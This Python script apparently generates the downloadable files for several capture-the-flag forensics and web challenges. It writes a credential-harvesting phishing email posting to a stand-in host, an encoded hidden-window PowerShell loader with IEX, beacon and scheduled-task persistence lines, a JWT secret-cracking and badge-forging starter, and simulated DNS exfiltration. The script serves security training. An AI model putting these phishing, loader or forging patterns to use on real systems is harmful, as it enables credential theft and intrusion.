"""
TinkerHub CTF - files for the extra challenges (board 25-33).

Regenerates every downloadable file for these challenges, deterministically,
straight into webapp/static/challenges/. Organizer-only script - not shown to
participants. Python standard library only.

    python3 extras/generate_all.py

Files written:
  payroll_update.eml      - Phish Tank (phishing email, harvest site hidden
                            in a Base64 HTML attachment)
  winlogon_events.jsonl   - Night Watch (Windows Security log export, one
                            JSON event per line)
  jwt_starter.py          - Forged Badge (crack a weak JWT secret with
                            wordlist.txt, then re-sign the badge)
  sysmon_process.jsonl    - Encoded Command (Sysmon process log; Word starts
                            PowerShell with a twice-encoded command)
  dns_queries.log         - Slow Leak (resolver log; one PC smuggles a file
                            out in base32 subdomain chunks)
  ecb_helper.py           - Cut & Paste (HTTP + block helpers, no answer)
  door_capture.txt        - Lockpick (annotated hex dump of one door-panel
                            session with the recon door controller)

File Clerk, Forged Badge, Cut & Paste and Double Spend are routes in
webapp/app.py (/ch10-/ch13); Lockpick's server is in recon/service.py.

All names, people and companies are fictional. Domains use the reserved
.example top-level domain and external IPs come from the documentation
ranges (198.51.100.0/24, 203.0.113.0/24), so none can belong to a real host.
"""
import base64
import datetime
import gzip
import json
import os
import random
import textwrap

OUT_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "webapp", "static", "challenges")

# Phish Tank: the flag is flag{<host the stolen passwords are posted to>}.
PHISH_HARVEST_HOST = "tinkercorp-salary-check.example"
FLAG_PHISH = "flag{" + PHISH_HARVEST_HOST + "}"

# Night Watch: the flag is flag{<backdoor account the intruder created>}.
BACKDOOR_ACCOUNT = "helpdesk_adm1n"
FLAG_NIGHT_WATCH = "flag{" + BACKDOOR_ACCOUNT + "}"


def out_path(name):
    return os.path.join(OUT_DIR, name)


def write_text(name, text):
    with open(out_path(name), "w", encoding="utf-8", newline="\n") as f:
        f.write(text)
    print(f"wrote {os.path.normpath(out_path(name))}")


# --- 1. Phish Tank -------------------------------------------------------------

PHISH_ATTACHMENT = f"""\
<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <title>TinkerCorp Payroll - Verify Your Account</title>
  <!-- kit: payroll-v2.1 -->
</head>
<body style="font-family: Arial, sans-serif; background: #f2f4f7;">
  <div style="max-width: 380px; margin: 60px auto; background: #fff; padding: 28px; border-radius: 6px;">
    <img src="https://www.tinkercorp.example/static/img/logo.png" alt="TinkerCorp" width="160">
    <h2>Payroll account verification</h2>
    <p>Sign in with your TinkerCorp email and password to keep receiving
    your salary. Unverified accounts are paused at 5 PM today.</p>
    <form method="POST" action="https://{PHISH_HARVEST_HOST}/collect.php">
      <input type="hidden" name="src" value="mail-1117">
      <p><input type="email" name="email" placeholder="you@tinkercorp.example" style="width: 100%;"></p>
      <p><input type="password" name="password" placeholder="Password" style="width: 100%;"></p>
      <p><button type="submit">Verify now</button></p>
    </form>
    <p style="font-size: 11px; color: #888;">&copy; 2026 TinkerCorp Payroll Services.
    <a href="https://www.tinkercorp.example/privacy">Privacy</a></p>
  </div>
</body>
</html>
"""

PHISH_BODY = """\
Dear Employee,

Our payroll system is moving to a new provider this month. To make sure
your November salary is paid on time, every employee must verify their
salary account TODAY.

Please open the attached form (Payroll_Verification.html) and sign in with
your TinkerCorp email and password. Accounts that are not verified by
5 PM today will be paused until the next pay cycle.

This is an automated message. Do not call the IT helpdesk about it; they
are not part of the payroll migration.

Regards,
TinkerCorp Payroll Team
"""

PHISH_BOUNDARY = "----=_Part_1117_480213.1790000533"


def make_phish_challenge():
    attachment = base64.b64encode(PHISH_ATTACHMENT.encode()).decode()
    attachment = "\n".join(textwrap.wrap(attachment, 76))
    eml = f"""\
Return-Path: <bounce-7731@mailblast-relay.example>
Received: from mailblast-relay.example (unknown [198.51.100.23])
        by mx1.tinkercorp.example with ESMTP id 4F2A91C0E2
        for <anita.joseph@tinkercorp.example>; Tue, 17 Nov 2026 07:42:13 +0000
Received: from [10.0.0.5] (unknown [203.0.113.140])
        by mailblast-relay.example with ESMTPSA id 77b1f0;
        Tue, 17 Nov 2026 07:42:11 +0000
Authentication-Results: mx1.tinkercorp.example;
        spf=fail (mx1.tinkercorp.example: domain of bounce-7731@mailblast-relay.example
        does not designate 198.51.100.23 as permitted sender)
        smtp.mailfrom=mailblast-relay.example;
        dkim=none (message not signed);
        dmarc=fail (p=NONE) header.from=tlnkercorp.example
From: "TinkerCorp Payroll" <payroll@tlnkercorp.example>
Reply-To: <payroll.helpdesk.2291@quickmail.example>
To: "Anita Joseph" <anita.joseph@tinkercorp.example>
Subject: ACTION REQUIRED: Verify your salary account before 5 PM today
Date: Tue, 17 Nov 2026 07:42:09 +0000
Message-ID: <20261117074209.1117@mailblast-relay.example>
X-Mailer: MassMailer Pro 4.2
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="{PHISH_BOUNDARY}"

This is a multi-part message in MIME format.

--{PHISH_BOUNDARY}
Content-Type: text/plain; charset="utf-8"
Content-Transfer-Encoding: 7bit

{PHISH_BODY}
--{PHISH_BOUNDARY}
Content-Type: text/html; charset="utf-8"; name="Payroll_Verification.html"
Content-Disposition: attachment; filename="Payroll_Verification.html"
Content-Transfer-Encoding: base64

{attachment}

--{PHISH_BOUNDARY}--
"""
    write_text("payroll_update.eml", eml)


# --- 2. Night Watch ------------------------------------------------------------

COMPUTER = "TC-FS01.tinkercorp.local"
DAY = datetime.datetime(2026, 11, 21, tzinfo=datetime.timezone.utc)
STAFF = [
    "a.joseph", "b.thomas", "c.varghese", "d.pillai", "e.kurian", "f.rahman", "g.menon",
    "h.iyer", "j.mathew", "k.mercer", "l.george", "m.nambiar", "n.das", "o.brandt",
    "p.krishnan", "r.unni", "s.paul", "t.babu", "v.raj", "w.chacko",
]
ADMINS = {"o.brandt", "k.mercer"}
ATTACKER_IP = "198.51.100.66"
SPRAYED = ["administrator", "admin", "backup", "svc_backup", "test", "scanner", "guest"]
MESSAGES = {
    4624: "An account was successfully logged on.",
    4625: "An account failed to log on.",
    4634: "An account was logged off.",
    4672: "Special privileges assigned to new logon.",
    4720: "A user account was created.",
    4732: "A member was added to a security-enabled local group.",
}


def staff_ip(name):
    return f"10.20.{1 + STAFF.index(name) % 4}.{20 + STAFF.index(name)}"


def event(t, event_id, target, ip="-", logon_type=None, subject="-", group=None):
    e = {
        "TimeCreated": t.strftime("%Y-%m-%dT%H:%M:%SZ"),
        "EventID": event_id,
        "Computer": COMPUTER,
        "TargetUserName": target,
        "SubjectUserName": subject,
        "IpAddress": ip,
    }
    if logon_type is not None:
        e["LogonType"] = logon_type
    if group:
        e["GroupName"] = group
    e["Message"] = MESSAGES[event_id]
    return (t, e)


def at(h, m, s=0):
    return DAY + datetime.timedelta(hours=h, minutes=m, seconds=s)


def make_night_watch_challenge():
    rng = random.Random(2126)
    events = []

    # A normal office day: network logons to the file share, a few typos.
    for name in STAFF:
        ip = staff_ip(name)
        for _ in range(rng.randint(5, 9)):
            start = at(rng.randint(8, 17), rng.randint(0, 59), rng.randint(0, 59))
            if rng.random() < 0.12:
                for k in range(rng.randint(1, 2)):
                    events.append(event(start - datetime.timedelta(seconds=20 - 7 * k), 4625, name, ip, 3))
            events.append(event(start, 4624, name, ip, 3))
            if name in ADMINS:
                events.append(event(start + datetime.timedelta(seconds=1), 4672, name, "-", subject=name))
            events.append(event(start + datetime.timedelta(minutes=rng.randint(3, 50)), 4634, name, "-", 3))

    # Decoy 1: IT creates a real account for a new hire during office hours.
    events.append(event(at(11, 4, 12), 4624, "o.brandt", staff_ip("o.brandt"), 10))
    events.append(event(at(11, 4, 13), 4672, "o.brandt", "-", subject="o.brandt"))
    events.append(event(at(11, 6, 40), 4720, "p.menon", subject="o.brandt"))
    events.append(event(at(11, 6, 58), 4732, "p.menon", subject="o.brandt", group="Remote Desktop Users"))
    events.append(event(at(11, 9, 5), 4634, "o.brandt", "-", 10))

    # Decoy 2: a staff member on the VPN mistypes their password late at night.
    for k in range(3):
        events.append(event(at(23, 41, 5 + 9 * k), 4625, "s.paul", "10.20.9.14", 3))
    events.append(event(at(23, 41, 40), 4624, "s.paul", "10.20.9.14", 3))
    events.append(event(at(23, 58, 2), 4634, "s.paul", "-", 3))

    # Decoy 3: the backup job logs in every night, from the backup server.
    for h in (1, 4):
        events.append(event(at(h, 0, 3), 4624, "svc_backup", "10.20.0.8", 3))
        events.append(event(at(h, 0, 4), 4672, "svc_backup", "-", subject="svc_backup"))
        events.append(event(at(h, 22, 51), 4634, "svc_backup", "-", 3))

    # The intruder: a password spray over Remote Desktop, one hit, a backdoor.
    t = at(2, 9, 31)
    for _round in range(6):
        for name in SPRAYED:
            t += datetime.timedelta(seconds=rng.randint(2, 6))
            events.append(event(t, 4625, name, ATTACKER_IP, 10))
    hit = at(2, 16, 40)
    events.append(event(hit, 4624, "svc_backup", ATTACKER_IP, 10))
    events.append(event(hit + datetime.timedelta(seconds=1), 4672, "svc_backup", "-", subject="svc_backup"))
    events.append(event(at(2, 18, 7), 4720, BACKDOOR_ACCOUNT, subject="svc_backup"))
    events.append(event(at(2, 18, 31), 4732, BACKDOOR_ACCOUNT, subject="svc_backup", group="Administrators"))
    events.append(event(at(2, 19, 55), 4634, "svc_backup", "-", 10))

    events.sort(key=lambda pair: (pair[0], pair[1]["EventID"]))
    write_text("winlogon_events.jsonl", "".join(json.dumps(e) + "\n" for _, e in events))


# --- 3. Forged Badge starter -------------------------------------------------------

JWT_STARTER = '''\
"""
Forged Badge starter script. Python 3 standard library only.

Usage (wordlist.txt must be in the same folder):
    python3 jwt_starter.py <your badge token>

It shows what is inside your badge, tries every word in wordlist.txt as
the signing secret, and then prints a new badge signed with that secret.
Two things to do before it works:
  1. Fill in the one blank in find_secret().
  2. Change NEW_ROLE to the role you want.
"""
import base64
import hashlib
import hmac
import json
import sys

NEW_ROLE = "visitor"  # the role written into your forged badge


def b64url_decode(part):
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)).decode()


def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def sign(secret, signing_input):
    """HS256: an HMAC-SHA256 of 'header.payload', keyed with the secret."""
    mac = hmac.new(secret.encode(), signing_input.encode(), hashlib.sha256)
    return b64url_encode(mac.digest())


def find_secret(signing_input, signature):
    with open("wordlist.txt", encoding="utf-8") as f:
        for line in f:
            word = line.strip()
            # Sign the badge with this word. If the result matches the real
            # signature, this word is the server's secret.
            if sign(____, signing_input) == signature:
                return word
    return None


if len(sys.argv) != 2:
    sys.exit("usage: python3 jwt_starter.py <your badge token>")

header_b64, payload_b64, signature = sys.argv[1].strip().split(".")
signing_input = header_b64 + "." + payload_b64
print("Header: ", b64url_decode(header_b64))
print("Payload:", b64url_decode(payload_b64))

secret = find_secret(signing_input, signature)
if secret is None:
    sys.exit("No word in wordlist.txt matched. Check the blank and the token.")
print("Secret: ", secret)

payload = json.loads(b64url_decode(payload_b64))
payload["role"] = NEW_ROLE
new_payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
new_signing_input = header_b64 + "." + new_payload_b64
print("New badge:")
print(new_signing_input + "." + sign(secret, new_signing_input))
'''


def make_jwt_starter():
    write_text("jwt_starter.py", JWT_STARTER)


# --- 4. Encoded Command ----------------------------------------------------------

FLAG_ENCODED = "flag{3nc0d3d_tw1c3_st1ll_c4ught}"
WORKSTATION = "TC-WS-042.tinkercorp.local"
WS_USER = "TINKERCORP\\r.unni"

# Stage 2 is an inert training sample: assignments and comments only, it does
# nothing if run. 203.0.113.0/24 is a documentation range.
STAGE2 = f"""\
# stage 2 - training sample, the live payload was removed by the IR team
$beacon   = 'http://203.0.113.45:8443/api/check-in'
$interval = 300
$implant  = '{FLAG_ENCODED}'
# next: persist with a scheduled task named 'OneDrive Sync Helper'
"""


def ps_encoded(script):
    """What powershell.exe -EncodedCommand expects: Base64 of UTF-16LE text."""
    return base64.b64encode(script.encode("utf-16-le")).decode()


def gzip_b64(text):
    return base64.b64encode(gzip.compress(text.encode(), mtime=0)).decode()


def make_encoded_command_challenge():
    rng = random.Random(4242)
    stage1 = (
        f"$s='{gzip_b64(STAGE2)}';"
        "$d=New-Object IO.Compression.GZipStream([IO.MemoryStream][Convert]::FromBase64String($s),"
        "[IO.Compression.CompressionMode]::Decompress);"
        "IEX (New-Object IO.StreamReader($d)).ReadToEnd()"
    )
    decoy = "Get-Service CcmExec | Select-Object Status, StartType | ConvertTo-Json -Compress"
    day = datetime.datetime(2026, 11, 24, tzinfo=datetime.timezone.utc)
    events = []
    pid = [4000]

    def proc(t, image, cmd, parent_image, parent_cmd, parent_pid, user=WS_USER):
        pid[0] += rng.randint(4, 60)
        events.append((t, {
            "UtcTime": t.strftime("%Y-%m-%d %H:%M:%S.") + f"{rng.randint(0, 999):03d}",
            "EventID": 1,
            "Computer": WORKSTATION,
            "User": user,
            "ProcessId": pid[0],
            "Image": image,
            "CommandLine": cmd,
            "ParentProcessId": parent_pid,
            "ParentImage": parent_image,
            "ParentCommandLine": parent_cmd,
        }))
        return pid[0]

    def t(h, m, s=0):
        return day + datetime.timedelta(hours=h, minutes=m, seconds=s)

    explorer = "C:\\Windows\\explorer.exe"
    sys32 = "C:\\Windows\\System32\\"
    ps = sys32 + "WindowsPowerShell\\v1.0\\powershell.exe"
    exp_pid = proc(t(8, 51, 2), explorer, explorer, sys32 + "userinit.exe", sys32 + "userinit.exe", 712)
    apps = [
        ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", '"chrome.exe"'),
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", '"OUTLOOK.EXE"'),
        ("C:\\Users\\r.unni\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe", '"Teams.exe" --system-initiated'),
        (sys32 + "notepad.exe", 'notepad.exe "C:\\Users\\r.unni\\Desktop\\todo.txt"'),
        (sys32 + "calc.exe", "calc.exe"),
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", '"EXCEL.EXE" "C:\\Users\\r.unni\\Documents\\budget_q4.xlsx"'),
    ]
    for _ in range(140):
        image, cmd = rng.choice(apps)
        proc(t(rng.randint(9, 17), rng.randint(0, 59), rng.randint(0, 59)), image, cmd, explorer, explorer, exp_pid)
    services = sys32 + "services.exe"
    for _ in range(60):
        proc(t(rng.randint(8, 18), rng.randint(0, 59), rng.randint(0, 59)), sys32 + "svchost.exe",
             sys32 + "svchost.exe -k netsvcs -p", services, services, 688, user="NT AUTHORITY\\SYSTEM")
    # Decoy 1: IT's inventory script (plain -File, no encoding).
    proc(t(9, 30, 11), ps, ps + " -NoProfile -ExecutionPolicy Bypass -File \\\\tc-fs01\\it$\\inventory.ps1",
         sys32 + "svchost.exe", sys32 + "svchost.exe -k netsvcs -p -s Schedule", 1204, user="NT AUTHORITY\\SYSTEM")
    # Decoy 2: the management agent really does use -EncodedCommand, harmlessly.
    ccm = sys32 + "CCM\\CcmExec.exe"
    for h in (10, 14):
        proc(t(h, 5, 40), ps, f"{ps} -NoLogo -NonInteractive -EncodedCommand {ps_encoded(decoy)}", ccm, ccm, 2288,
             user="NT AUTHORITY\\SYSTEM")
    # The attack: a macro in an emailed document starts hidden PowerShell.
    word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
    word_cmd = f'"{word}" /n "C:\\Users\\r.unni\\Downloads\\Invoice_TC-88213.docm" /o ""'
    word_pid = proc(t(11, 47, 3), word, word_cmd, explorer, explorer, exp_pid)
    ps_cmd = f"powershell.exe -nop -w hidden -enc {ps_encoded(stage1)}"
    ps_pid = proc(t(11, 47, 9), ps, ps_cmd, word, word_cmd, word_pid)
    for i, child in enumerate(("whoami.exe /all", "net.exe group \"Domain Admins\" /domain",
                               "nltest.exe /dclist:tinkercorp.local", 'schtasks.exe /create /tn "OneDrive Sync Helper" /sc hourly /tr powershell.exe')):
        image = sys32 + child.split()[0]
        proc(t(11, 47, 31 + 6 * i), image, child, ps, ps_cmd, ps_pid)
    events.sort(key=lambda pair: pair[1]["UtcTime"])
    write_text("sysmon_process.jsonl", "".join(json.dumps(e) + "\n" for _, e in events))


# --- 5. Slow Leak -------------------------------------------------------------------

FLAG_SLOW_LEAK = "flag{dns_1s_4_l34ky_p1p3}"
EXFIL_HOST = "10.20.3.88"
EXFIL_ZONE = "t.cdn-metrics.example"
EXFIL_CHUNK = 30  # base32 characters per label

LEAKED_FILE = f"""\
FILE q4_payroll_summary.csv
dept,headcount,monthly_total_inr
engineering,41,4920000
facilities,9,612000
finance,7,588000
sales,23,2116000
# export key: {FLAG_SLOW_LEAK}
"""


def make_slow_leak_challenge():
    rng = random.Random(8080)
    data = LEAKED_FILE.encode()
    data += b" " * (-len(data) % 5)  # whole base32 groups, so no '=' padding is needed
    encoded = base64.b32encode(data).decode().lower()
    chunks = [encoded[i:i + EXFIL_CHUNK] for i in range(0, len(encoded), EXFIL_CHUNK)]
    day = datetime.datetime(2026, 11, 22, tzinfo=datetime.timezone.utc)
    lines = []

    def log(when, client, qtype, name, rcode="NOERROR"):
        lines.append((when, f"{when.strftime('%Y-%m-%dT%H:%M:%S')}.{rng.randint(0, 999):03d}Z {client} {qtype} {name} {rcode}"))

    normal = ["intranet.tinkercorp.local", "mail.tinkercorp.local", "tc-fs01.tinkercorp.local",
              "www.search-engine.example", "news.example", "cdn.video-site.example", "login.office-suite.example",
              "teams.chat-app.example", "update.os-vendor.example", "time.ntp.example", "api.weather.example",
              "static.cdn-metrics.example"]
    clients = [f"10.20.{rng.randint(1, 4)}.{rng.randint(10, 200)}" for _ in range(30)] + [EXFIL_HOST]
    for _ in range(1500):
        when = day + datetime.timedelta(seconds=rng.randint(8 * 3600, 18 * 3600))
        name = rng.choice(normal)
        log(when, rng.choice(clients), rng.choice(["A", "A", "A", "AAAA"]), name,
            "NXDOMAIN" if rng.random() < 0.02 else "NOERROR")
    # Decoy: antivirus cloud lookups also put long random-looking hex into names.
    for _ in range(60):
        when = day + datetime.timedelta(seconds=rng.randint(8 * 3600, 18 * 3600))
        digest = "%032x" % rng.getrandbits(128)
        log(when, rng.choice(clients[:30]), "A", f"{digest}.avqs.av-vendor.example")
    # The leak: one chunk every few seconds, retries on timeouts, out of order.
    order = list(range(len(chunks)))
    for i in range(0, len(order) - 1, 3):
        if rng.random() < 0.6:
            order[i], order[i + 1] = order[i + 1], order[i]
    order += rng.sample(range(len(chunks)), 5)  # retried chunks arrive twice
    when = day + datetime.timedelta(hours=13, minutes=2, seconds=7)
    for n in order:
        when += datetime.timedelta(seconds=rng.randint(3, 9))
        log(when, EXFIL_HOST, "TXT", f"{n:03d}-{chunks[n]}.{EXFIL_ZONE}", rng.choice(["NXDOMAIN", "NOERROR"]))
    lines.sort(key=lambda pair: pair[1])
    write_text("dns_queries.log", "".join(line + "\n" for _, line in lines))


# --- 6. Cut & Paste helper ---------------------------------------------------------

ECB_HELPER = '''\
"""
Cut & Paste helper. Python 3 standard library only. It does NOT solve the
challenge: it only saves you typing while you experiment.

    python3 -i ecb_helper.py          # then call the functions below

    c = register("alice")             # the profile cookie for that name, as bytes
    show(c)                           # print it as 16-byte blocks
    check(c)                          # send a cookie back; prints who the server thinks you are

register() takes any Python string, so names can hold characters you
cannot type into a web form, for example "A" * 11 + "\\x05".
"""
import urllib.parse
import urllib.request

BASE = "http://10.10.10.11:5000"  # the web portal, as seen from the browser terminal
BLOCK = 16


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


_opener = urllib.request.build_opener(_NoRedirect)


def register(name):
    data = urllib.parse.urlencode({"name": name}).encode("latin-1")
    try:
        resp = _opener.open(BASE + "/ch12/register", data=data, timeout=5)
    except urllib.error.HTTPError as e:  # the 302 back to /ch12 lands here
        resp = e
    for header in resp.headers.get_all("Set-Cookie") or []:
        if header.startswith("profile="):
            return bytes.fromhex(header.split("=", 1)[1].split(";")[0])
    raise RuntimeError("no profile cookie came back - is the name allowed?")


def show(cookie):
    for i in range(0, len(cookie), BLOCK):
        print(f"block {i // BLOCK}: {cookie[i:i + BLOCK].hex()}")


def check(cookie):
    req = urllib.request.Request(BASE + "/ch12", headers={"Cookie": "profile=" + cookie.hex()})
    page = urllib.request.urlopen(req, timeout=5).read().decode()
    for line in page.splitlines():
        if "Signed in" in line or "flag{" in line or "rejected" in line:
            print(line.strip())
    return page
'''


def make_ecb_helper():
    write_text("ecb_helper.py", ECB_HELPER)


# --- 7. Lockpick capture --------------------------------------------------------------

DOOR_MAGIC = b"TD"
DOOR_VERSION = 1


def door_packet(cmd, seq, payload):
    """Same framing as recon/service.py: magic, version, cmd, seq, len, payload, xor."""
    body = DOOR_MAGIC + bytes([DOOR_VERSION, cmd, seq, len(payload)]) + payload
    check = 0
    for b in body:
        check ^= b
    return body + bytes([check])


def hexline(direction, packet):
    return direction + " " + " ".join(f"{b:02x}" for b in packet)


def make_door_capture():
    token = bytes.fromhex("5e17a0c4")
    exchange = [
        (">>", door_packet(0x01, 1, b"panel-07")),
        ("<<", door_packet(0x81, 1, token)),
        (">>", door_packet(0x02, 2, token)),
        ("<<", door_packet(0x82, 2, b"front:locked lobby:locked server-room:locked")),
        (">>", door_packet(0x03, 3, token + b"lobby")),
        ("<<", door_packet(0x83, 3, b"lobby:open for 10s")),
        (">>", door_packet(0x04, 4, token)),
        ("<<", door_packet(0x84, 4, b"bye")),
    ]
    out = [
        "# Capture: door panel 07 talking to the door controller (TCP port 5151).",
        "# Recorded Fri 20 Nov 2026 08:59. One line per message:",
        "#   >> panel to controller     << controller to panel",
        "# Bytes are hex. Nothing else was on the wire.",
        "",
    ]
    out += [hexline(d, p) for d, p in exchange]
    write_text("door_capture.txt", "\n".join(out) + "\n")


if __name__ == "__main__":
    os.makedirs(OUT_DIR, exist_ok=True)
    make_phish_challenge()
    make_night_watch_challenge()
    make_jwt_starter()
    make_encoded_command_challenge()
    make_slow_leak_challenge()
    make_ecb_helper()
    make_door_capture()
